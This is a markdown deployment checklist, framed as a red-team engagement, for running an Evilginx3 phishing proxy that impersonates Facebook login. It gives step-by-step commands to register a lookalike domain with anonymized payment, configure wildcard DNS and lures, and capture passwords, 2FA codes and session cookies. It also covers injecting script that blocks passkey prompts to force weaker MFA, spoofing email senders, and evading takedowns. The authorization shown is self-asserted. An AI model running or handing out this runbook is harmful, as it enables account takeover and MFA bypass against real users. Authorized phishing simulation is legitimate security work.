# Facebook OAuth Phishing - Quick Start Checklist
## Engagement: SOW-2026-001 (0fuku.org Red Team Assessment)

---

## Pre-Deployment Checklist

### ☐ Authorization
- [ ] SOW-2026-001 signed by asset owner (Akaza ZeroFUKU)
- [ ] Engagement period confirmed: 2026-10-27 to 2026-12-31
- [ ] Target user list defined (internal 0fuku.org users)
- [ ] Emergency contact confirmed: onlyh3x@protonmail.com

### ☐ Infrastructure Procurement
- [ ] VPS provisioned (Ubuntu/Debian, 2GB+ RAM, public IPv4)
- [ ] Phishing domain registered (e.g., fb-security.com)
- [ ] WHOIS privacy enabled
- [ ] Payment method anonymized (crypto/prepaid)

### ☐ DNS Configuration
- [ ] A record created: `yourdomain.com → VPS_IP`
- [ ] Wildcard record: `*.yourdomain.com → VPS_IP`
- [ ] NS records: `ns1/ns2.yourdomain.com → VPS_IP`
- [ ] NS delegation configured at registrar
- [ ] DNS propagation verified (dig/nslookup)

### ☐ Binary & Phishlets
- [ ] Evilginx3 built successfully: `build/evilginx.exe` (72MB)
- [ ] Facebook phishlet present: `phishlets/facebook.yaml`
- [ ] All tests passing: `go test -v ./core -run TestFacebook`

---

## Deployment Checklist

### ☐ VPS Setup
- [ ] SSH access configured (key-based auth recommended)
- [ ] Operator IP whitelisted in firewall
- [ ] System packages updated: `apt update && apt upgrade -y`
- [ ] Required packages installed: git, build-essential, ufw, fail2ban
- [ ] Firewall configured: ports 80, 443, 53 open

Run automated setup:
```bash
scp scripts/setup_vps.sh root@YOUR_VPS_IP:/root/
ssh root@YOUR_VPS_IP
chmod +x /root/setup_vps.sh
/root/setup_vps.sh
```

### ☐ Transfer Files to VPS
```bash
# From Windows machine
scp C:/Users/ADMIN/Desktop/Github/Evilginx3/build/evilginx root@YOUR_VPS_IP:/opt/evilginx/
scp -r C:/Users/ADMIN/Desktop/Github/Evilginx3/phishlets root@YOUR_VPS_IP:/opt/evilginx/
```

### ☐ Evilginx Configuration
```bash
# SSH into VPS
ssh root@YOUR_VPS_IP

# Start Evilginx interactively
cd /opt/evilginx
./evilginx -p ./phishlets -c ~/.evilginx
```

Inside Evilginx REPL:
```
: config domain fb-security.com
: config ipv4 external YOUR_VPS_IP
: phishlets enable facebook
: phishlets hostname facebook fb-security.com
: lures create facebook
: lures get-url 0
```

### ☐ SSL/TLS Verification
- [ ] HTTPS accessible: `curl -I https://facebook.fb-security.com`
- [ ] Certificate valid (Let's Encrypt)
- [ ] No browser warnings when visiting lure URL
- [ ] All subdomains resolve (facebook, mfb, staticxx, etc.)

---

## Testing Checklist

### ☐ Visual Verification
- [ ] Lure URL loads Facebook login page
- [ ] URL bar shows phishing domain (not facebook.com)
- [ ] Green SSL lock icon displayed
- [ ] Page styling/layout matches real Facebook
- [ ] All images/CSS/JS load correctly
- [ ] Mobile view works (m.facebook.com → mfb.yourdomain.com)

### ☐ Functional Testing (Test Account Only)
- [ ] Login form accepts input
- [ ] Submit button triggers POST request
- [ ] Redirects through Facebook OAuth flow
- [ ] 2FA prompt appears (if enabled on test account)
- [ ] Final redirect to real facebook.com after auth
- [ ] Session captured in Evilginx (`: sessions`)

### ☐ Session Capture Verification
```bash
# Inside Evilginx REPL
: sessions

# Verify captured data:
# - Username/email
# - Password (if not hashed client-side)
# - 2FA code (approvals_code)
# - Session cookies: c_user, xs, datr
```

### ☐ FIDO2/WebAuthn Bypass Validation
- [ ] JS injection loaded (check browser console logs)
- [ ] `navigator.credentials.get()` blocked
- [ ] Passkey prompts do NOT appear
- [ ] Falls back to password + SMS/app 2FA

---

## Campaign Deployment Checklist

### ☐ Lure Customization
- [ ] Redirect URL set: `: lures edit 0 redirect_url https://www.facebook.com`
- [ ] Tracking parameters added (optional): `: lures edit 0 params campaign=test`
- [ ] User-agent filtering configured (optional)

### ☐ Phishing Email/SMS
- [ ] Email template created (see DEPLOYMENT_GUIDE_FACEBOOK.md)
- [ ] Lure URL embedded in email body
- [ ] Sender domain configured (SMTP relay or spoofed sender)
- [ ] Target user list confirmed (in-scope only)
- [ ] Test email sent to operator-controlled account

### ☐ Delivery Method
- [ ] SMTP relay configured (if using email)
- [ ] SMS service configured (Twilio/Nexmo, if authorized)
- [ ] QR code generated (if using physical/social media vector)
- [ ] Delivery tracking enabled

---

## Operational Monitoring Checklist

### ☐ Real-Time Monitoring
- [ ] Evilginx logs tailed: `journalctl -u evilginx -f`
- [ ] Session capture alerts configured (email/Telegram)
- [ ] Disk space monitored (logs can grow large)
- [ ] VPS uptime/availability monitored

### ☐ Security Monitoring
- [ ] No out-of-scope users captured (check session IPs/emails)
- [ ] No service degradation or errors
- [ ] No takedown notices received (DNS, hosting provider)
- [ ] OPSEC maintained (VPN used when accessing VPS)

---

## Evidence Collection Checklist

### ☐ Session Export
```bash
# Export all sessions
cd /opt/evilginx
./scripts/export_evidence.sh
```

- [ ] All sessions exported to encrypted archive
- [ ] Logs included in export
- [ ] Evidence summary generated
- [ ] Archive encrypted with GPG (AES-256)
- [ ] SHA256 hash recorded

### ☐ Transfer to Secure Storage
```bash
# Download encrypted archive
scp root@YOUR_VPS_IP:~/evilginx_evidence_*.tar.gz.gpg /secure/local/path/
```

- [ ] Transferred to offline encrypted storage
- [ ] Integrity verified (SHA256 hash match)
- [ ] Passphrase stored in password manager
- [ ] Original deleted from VPS after confirmed transfer

---

## Reporting Checklist

### ☐ Technical Report Sections
- [ ] Executive summary (1-2 pages)
- [ ] Attack methodology
- [ ] Session capture evidence (redacted credentials)
- [ ] FIDO2/WebAuthn bypass demonstration
- [ ] Phishing success metrics (click rate, submission rate)
- [ ] CVSS scores for findings
- [ ] Remediation recommendations

### ☐ Deliverables
- [ ] Final technical report (PDF)
- [ ] Encrypted evidence archive
- [ ] Phishing campaign metrics
- [ ] Cleanup verification log

---

## Cleanup & Decommission Checklist

### ☐ VPS Cleanup
```bash
# Secure wipe and deletion
ssh root@YOUR_VPS_IP
cd /opt/evilginx/scripts
./cleanup_vps.sh
```

- [ ] Evilginx service stopped
- [ ] Session data securely wiped (shred -n 10)
- [ ] Logs deleted
- [ ] Binaries removed
- [ ] Configuration deleted

### ☐ DNS Cleanup
- [ ] A record deleted at registrar
- [ ] Wildcard (*.) record deleted
- [ ] NS delegation removed
- [ ] DNS propagation verified (no longer resolves)

### ☐ Infrastructure Destruction
- [ ] VPS instance terminated (DigitalOcean/AWS/Linode)
- [ ] EBS volumes deleted (if AWS)
- [ ] Snapshots deleted
- [ ] IP address released

### ☐ Domain Disposal
- [ ] Domain set to expire (no renewal)
- [ ] OR transferred to security research sinkhole
- [ ] OR immediately deleted at registrar

### ☐ Final Evidence Handling
- [ ] Encrypted evidence in secure storage confirmed
- [ ] Report delivered to asset owner
- [ ] 7-day retention countdown started
- [ ] Evidence destruction scheduled (calendar reminder)
- [ ] Engagement log updated with decommission date

---

## Compliance Verification (SOW-2026-001)

### ☐ Authorization Compliance
- [ ] Testing restricted to in-scope assets only (0fuku.org domains)
- [ ] Phishing limited to defined user list
- [ ] No third-party systems accessed
- [ ] No production data exfiltrated beyond PoC evidence

### ☐ Data Handling Compliance
- [ ] All captured credentials encrypted at rest
- [ ] Evidence stored on operator-controlled media only
- [ ] No credentials transmitted in plaintext
- [ ] No evidence uploaded to cloud/third-party services

### ☐ Reporting Compliance
- [ ] Critical findings escalated within 2 hours (if applicable)
- [ ] Final report delivered by 2027-01-14 (per SOW)
- [ ] Evidence retained max 7 days after report delivery
- [ ] Secure destruction verified

### ☐ Decommission Compliance
- [ ] Infrastructure taken offline within 7 days of engagement close
- [ ] All operator-controlled domains/servers decommissioned
- [ ] Evidence destruction completed after retention period
- [ ] Asset owner notified of cleanup completion

---

## Emergency Procedures

### ☐ If Out-of-Scope User Captured
1. **STOP** phishing campaign immediately
2. Disable lure: `: lures delete 0`
3. Notify asset owner: onlyh3x@protonmail.com
4. Delete captured session: `: sessions delete [ID]`
5. Document incident in engagement log

### ☐ If Service Disruption Detected
1. **STOP** all testing
2. Disable phishlet: `: phishlets disable facebook`
3. Escalate to asset owner
4. Document impact and root cause
5. Await approval before resuming

### ☐ If Takedown Notice Received
1. **IMMEDIATELY** take infrastructure offline
2. Preserve logs and evidence
3. Notify asset owner
4. Respond to notice (authorized testing, will decommission)
5. Accelerate cleanup timeline

---

## Contact Information

**Operator**: Akaza ZeroFUKU  
**Email**: onlyh3x@protonmail.com  
**Engagement**: SOW-2026-001  
**Period**: 2026-10-27 to 2026-12-31  
**Report Due**: 2027-01-14  

**Emergency Escalation**: onlyh3x@protonmail.com (within 2 hours for critical findings)

---

**Document Version**: 1.0  
**Last Updated**: 2026-10-27  
**Classification**: CONFIDENTIAL - Authorized Testing Only

---

## Quick Command Reference

### Evilginx REPL Commands
```bash
config domain <domain>           # Set phishing domain
config ipv4 external <ip>        # Set VPS IP
phishlets                        # List phishlets
phishlets enable facebook        # Enable phishlet
phishlets hostname facebook <domain>  # Set hostname
lures create facebook            # Create lure
lures get-url 0                  # Get lure URL
lures edit 0 redirect_url <url>  # Set redirect
sessions                         # List captured sessions
sessions <id>                    # View session details
certs                            # View SSL certificates
```

### System Commands
```bash
# Start Evilginx
./evilginx -p ./phishlets -c ~/.evilginx

# View logs
journalctl -u evilginx -f

# Export sessions
./scripts/export_evidence.sh

# Cleanup
./scripts/cleanup_vps.sh

# DNS check
dig yourdomain.com +short
dig test.yourdomain.com +short

# Test HTTPS
curl -I https://facebook.yourdomain.com
```

---

**Ready to Deploy?** Follow this checklist step-by-step and refer to `DEPLOYMENT_GUIDE_FACEBOOK.md` for detailed instructions.
